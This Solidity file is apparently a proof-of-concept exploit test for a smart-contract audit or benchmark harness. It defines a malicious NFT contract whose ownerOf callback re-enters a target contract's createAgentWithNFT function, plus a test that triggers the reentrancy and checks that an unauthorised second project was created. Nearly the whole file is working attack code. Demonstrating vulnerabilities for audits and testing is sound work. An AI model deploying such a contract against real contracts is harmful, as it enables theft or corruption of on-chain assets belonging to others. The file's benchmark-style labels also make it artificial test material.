// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract MaliciousNFT_485_L10_r1 {
    address public blueprint;
    address public attacker;
    bytes32 public reenterProjectId;
    string public reenterProposal;
    string public reenterServerURL;
    uint256 public reenterTokenId;
    bool public shouldReenter;

    constructor(address _blueprint, address _attacker) {
        blueprint = _blueprint;
        attacker = _attacker;
    }

    function setReenter(
        bytes32 _projectId,
        string memory _proposal,
        string memory _serverURL,
        uint256 _tokenId
    ) external {
        reenterProjectId = _projectId;
        reenterProposal = _proposal;
        reenterServerURL = _serverURL;
        reenterTokenId = _tokenId;
        shouldReenter = true;
    }

    function ownerOf(uint256 tokenId) public view returns (address) {
        if (shouldReenter && tokenId == 1) {
            bytes memory data = abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                reenterProjectId,
                reenterProposal,
                address(0),
                reenterServerURL,
                reenterTokenId
            );
            address target = blueprint;
            assembly {
                let success := call(gas(), target, 0, add(data, 0x20), mload(data), 0, 0)
            }
        }
        return attacker;
    }
}

contract Exploit_485_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);

        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MaliciousNFT_485_L10_r1 malicious = new MaliciousNFT_485_L10_r1(address(blueprint), attacker);
        blueprint.setNFTContractAddress(address(malicious));

        bytes32 projectId1 = keccak256("project1");
        bytes32 projectId2 = keccak256("project2");

        malicious.setReenter(projectId2, "proposal2", "url2", 2);

        vm.prank(attacker);
        blueprint.createAgentWithNFT(projectId1, "proposal1", address(0), "url1", 1);

        bool exists;
        try blueprint.getProjectInfo(projectId2) returns (address, bytes32, bytes32[] memory) {
            exists = true;
        } catch {
            exists = false;
        }
        assertTrue(exists, "reentrancy did not create projectId2");
    }
}
